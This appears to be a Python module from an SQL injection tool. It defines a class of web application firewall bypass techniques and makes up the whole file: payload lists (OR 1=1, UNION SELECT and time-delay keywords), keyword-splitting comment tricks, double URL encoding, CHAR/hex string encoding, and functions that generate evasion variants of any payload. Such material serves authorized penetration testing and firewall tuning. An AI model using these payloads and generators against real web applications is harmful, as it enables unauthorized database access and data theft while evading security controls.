"""WAF bypass techniques for SQL injection."""

from typing import List, Dict, Callable
import urllib.parse
import random
import string


class WAFBypass:
    """WAF bypass techniques and payload transformations."""

    # Whitespace alternatives by DBMS
    WHITESPACE_ALTERNATIVES = {
        'generic': [
            '/**/',      # Multi-line comment
            '%09',       # Tab
            '%0A',       # Line feed
            '%0B',       # Vertical tab
            '%0C',       # Form feed
            '%0D',       # Carriage return
            '%A0',       # Non-breaking space
            '+',         # URL-encoded space alternative
            '%20',       # URL-encoded space
        ],
        'mysql': [
            '/**/',
            '%09',
            '%0A',
            '%0B',
            '%0C',
            '%0D',
            '%A0',
            '/*!*/',     # MySQL conditional comment
            '/*!50000*/', # Version-specific comment
        ],
        'mssql': [
            '/**/',
            '%09',
            '%0A',
            '%0D',
            '%00',       # Null byte
        ],
        'oracle': [
            '/**/',
            '%09',
            '%0A',
            '%0D',
            '%0C',
            '%00',
        ],
        'postgresql': [
            '/**/',
            '%09',
            '%0A',
            '%0D',
            '%0C',
        ],
        'sqlite': [
            '/**/',
            '%09',
            '%0A',
            '%0D',
            '%0C',
        ],
    }

    # Comment styles for breaking up keywords
    COMMENT_STYLES = [
        '/**/',
        '/**//**/',
        '/*anything*/',
        '/*!*/',
        '/*!50000*/',
        '-- \n',
        '#\n',
    ]

    # Case variations for keywords
    @staticmethod
    def get_case_variations(keyword: str) -> List[str]:
        """Generate case variations of a keyword."""
        variations = [keyword.upper(), keyword.lower()]
        # Mixed case
        mixed = ''
        for i, c in enumerate(keyword):
            mixed += c.upper() if i % 2 == 0 else c.lower()
        variations.append(mixed)
        # Reverse mixed
        mixed2 = ''
        for i, c in enumerate(keyword):
            mixed2 += c.lower() if i % 2 == 0 else c.upper()
        variations.append(mixed2)
        return list(set(variations))

    # No-space bypass techniques
    NO_SPACE_PAYLOADS = [
        # Using comments instead of spaces
        "'/**/AND/**/1=1--",
        "'/**/OR/**/1=1--",
        "'/**/UNION/**/SELECT/**/NULL--",

        # Using parentheses
        "'AND(1=1)--",
        "'OR(1=1)--",
        "'UNION(SELECT(NULL))--",

        # Using %09 (tab)
        "'%09AND%091=1--",
        "'%09OR%091=1--",

        # Using %0A (newline)
        "'%0AAND%0A1=1--",
        "'%0AOR%0A1=1--",

        # Using + (plus sign, URL decoded as space)
        "'+AND+1=1--",
        "'+OR+1=1--",
    ]

    # No-comma bypass techniques (for UNION/functions)
    NO_COMMA_PAYLOADS = {
        'union': [
            # Using JOIN instead of comma
            "' UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b--",
            "' UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b JOIN (SELECT 3)c--",

            # Using OFFSET for LIMIT without comma
            "' UNION SELECT 1 LIMIT 1 OFFSET 0--",
        ],
        'substring': {
            # SUBSTR without comma (MySQL)
            'mysql': "SUBSTRING(({query}) FROM {pos} FOR {len})",
            # MID alternative
            'mysql_mid': "MID(({query}),{pos},{len})",
            # SUBSTR with FROM..FOR (PostgreSQL)
            'postgresql': "SUBSTRING(({query}) FROM {pos} FOR {len})",
        },
        'if_case': {
            # CASE instead of IF
            'generic': "CASE WHEN ({condition}) THEN ({true_val}) ELSE ({false_val}) END",
        },
    }

    # No-quotes bypass techniques
    NO_QUOTES_PAYLOADS = {
        'mysql': [
            # Using HEX
            "0x{hex_string}",  # SELECT 0x41424344 = 'ABCD'
            # Using CHAR
            "CHAR({ascii_codes})",  # CHAR(65,66,67,68) = 'ABCD'
            # Using CONCAT with CHAR
            "CONCAT(CHAR({c1}),CHAR({c2}))",
        ],
        'mssql': [
            # Using CHAR
            "CHAR({ascii_codes})",
            # Concatenation
            "CHAR({c1})+CHAR({c2})",
        ],
        'oracle': [
            # Using CHR
            "CHR({c1})||CHR({c2})",
        ],
        'postgresql': [
            # Using CHR
            "CHR({c1})||CHR({c2})",
            # Dollar quoting
            "$${string}$$",
        ],
    }

    # No-equals bypass techniques
    NO_EQUALS_PAYLOADS = [
        # Using LIKE
        "' AND 1 LIKE 1--",
        "' OR 1 LIKE 1--",

        # Using REGEXP (MySQL)
        "' AND 1 REGEXP 1--",

        # Using RLIKE (MySQL)
        "' AND 1 RLIKE 1--",

        # Using comparison operators
        "' AND 1<2 AND 2>1--",
        "' AND NOT 1<>1--",

        # Using BETWEEN
        "' AND 1 BETWEEN 0 AND 2--",

        # Using IN
        "' AND 1 IN (1)--",

        # Using STRCMP (MySQL, returns 0 for equal)
        "' AND STRCMP(1,1)--",

        # Using XOR (for boolean)
        "' AND 1 XOR 0--",
    ]

    # Keyword bypass using comments
    KEYWORD_BYPASS = {
        'SELECT': ['SEL/**/ECT', 'S/**/ELECT', 'SE/**/LECT', '%53ELECT', 'sElEcT'],
        'UNION': ['UNI/**/ON', 'UN/**/ION', '%55NION', 'uNiOn'],
        'WHERE': ['WHE/**/RE', 'WH/**/ERE', '%57HERE', 'wHeRe'],
        'FROM': ['FR/**/OM', 'F/**/ROM', '%46ROM', 'fRoM'],
        'AND': ['AN/**/D', 'A/**/ND', '%41ND', 'aNd'],
        'OR': ['O/**/R', '%4FR', 'oR'],
        'ORDER': ['ORD/**/ER', 'OR/**/DER', 'oRdEr'],
        'BY': ['B/**/Y', 'bY'],
        'GROUP': ['GRO/**/UP', 'gRoUp'],
        'HAVING': ['HAV/**/ING', 'hAvInG'],
        'INSERT': ['INS/**/ERT', 'iNsErT'],
        'UPDATE': ['UPD/**/ATE', 'uPdAtE'],
        'DELETE': ['DEL/**/ETE', 'dElEtE'],
        'DROP': ['DR/**/OP', 'dRoP'],
        'NULL': ['NU/**/LL', 'nUlL'],
        'SLEEP': ['SLE/**/EP', 'sLeEp'],
        'BENCHMARK': ['BENCH/**/MARK', 'bEnChMaRk'],
        'WAITFOR': ['WAIT/**/FOR', 'wAiTfOr'],
        'DELAY': ['DEL/**/AY', 'dElAy'],
    }

    # URL encoding variations
    ENCODING_VARIATIONS = {
        'single_quote': ["'", "%27", "%2527", "%%32%37", "%252527"],
        'double_quote': ['"', "%22", "%2522"],
        'space': [" ", "%20", "%2520", "+", "%09", "%0A"],
        'equal': ["=", "%3D", "%253D"],
        'open_paren': ["(", "%28", "%2528"],
        'close_paren': [")", "%29", "%2529"],
        'semicolon': [";", "%3B", "%253B"],
        'hash': ["#", "%23", "%2523"],
        'dash': ["-", "%2D", "%252D"],
        'slash': ["/", "%2F", "%252F"],
        'asterisk': ["*", "%2A", "%252A"],
    }

    # Scientific notation bypass (for numeric contexts)
    SCIENTIFIC_NOTATION = [
        "1e0",  # = 1
        "1e1",  # = 10
        "0e0",  # = 0
        "1.e(1)",  # Scientific notation
        "1E0",
    ]

    @classmethod
    def replace_spaces(cls, payload: str, dbms: str = 'generic') -> List[str]:
        """Generate payloads with space replacements."""
        alternatives = cls.WHITESPACE_ALTERNATIVES.get(dbms, cls.WHITESPACE_ALTERNATIVES['generic'])
        results = []
        for alt in alternatives:
            results.append(payload.replace(' ', alt))
        return results

    @classmethod
    def break_keywords(cls, payload: str) -> List[str]:
        """Break up SQL keywords with comments."""
        results = [payload]
        for keyword, bypasses in cls.KEYWORD_BYPASS.items():
            if keyword.lower() in payload.lower():
                for bypass in bypasses:
                    # Case-insensitive replacement
                    import re
                    new_payload = re.sub(keyword, bypass, payload, flags=re.IGNORECASE)
                    if new_payload != payload:
                        results.append(new_payload)
        return results

    @classmethod
    def double_url_encode(cls, payload: str) -> str:
        """Double URL encode a payload."""
        return urllib.parse.quote(urllib.parse.quote(payload, safe=''), safe='')

    @classmethod
    def hex_encode_string(cls, string: str) -> str:
        """Convert string to hex for MySQL."""
        return '0x' + string.encode().hex()

    @classmethod
    def char_encode_string(cls, string: str, dbms: str = 'mysql') -> str:
        """Convert string to CHAR() function calls."""
        ascii_codes = [str(ord(c)) for c in string]
        if dbms == 'mysql':
            return f"CHAR({','.join(ascii_codes)})"
        elif dbms == 'mssql':
            return '+'.join([f"CHAR({code})" for code in ascii_codes])
        elif dbms in ['oracle', 'postgresql']:
            return '||'.join([f"CHR({code})" for code in ascii_codes])
        return f"CHAR({','.join(ascii_codes)})"

    @classmethod
    def random_case(cls, payload: str) -> str:
        """Randomize case of SQL keywords."""
        result = ''
        for c in payload:
            if c.isalpha():
                result += c.upper() if random.random() > 0.5 else c.lower()
            else:
                result += c
        return result

    @classmethod
    def add_random_comments(cls, payload: str) -> str:
        """Add random inline comments to break up payload."""
        words = payload.split()
        result = []
        for i, word in enumerate(words):
            result.append(word)
            if i < len(words) - 1 and random.random() > 0.5:
                result.append('/**/')
        return ' '.join(result).replace(' /**/ ', '/**/')

    @classmethod
    def generate_bypass_variants(cls, payload: str, dbms: str = 'generic') -> List[str]:
        """Generate multiple bypass variants of a payload."""
        variants = [payload]

        # Space replacements
        variants.extend(cls.replace_spaces(payload, dbms))

        # Keyword breaking
        variants.extend(cls.break_keywords(payload))

        # Random case
        variants.append(cls.random_case(payload))

        # Add random comments
        variants.append(cls.add_random_comments(payload))

        # Double URL encode
        variants.append(cls.double_url_encode(payload))

        return list(set(variants))  # Remove duplicates

    @classmethod
    def get_no_space_variant(cls, payload: str, method: str = 'comment') -> str:
        """Convert payload to no-space variant."""
        if method == 'comment':
            return payload.replace(' ', '/**/')
        elif method == 'tab':
            return payload.replace(' ', '%09')
        elif method == 'newline':
            return payload.replace(' ', '%0A')
        elif method == 'plus':
            return payload.replace(' ', '+')
        elif method == 'parentheses':
            # Wrap terms in parentheses
            import re
            return re.sub(r'(\w+)\s+(\w+)', r'\1(\2)', payload)
        return payload

    @classmethod
    def get_no_comma_union(cls, columns: int) -> str:
        """Generate UNION SELECT without commas using JOIN."""
        joins = ' JOIN '.join([f"(SELECT NULL)t{i}" for i in range(columns)])
        return f"UNION SELECT * FROM {joins}"
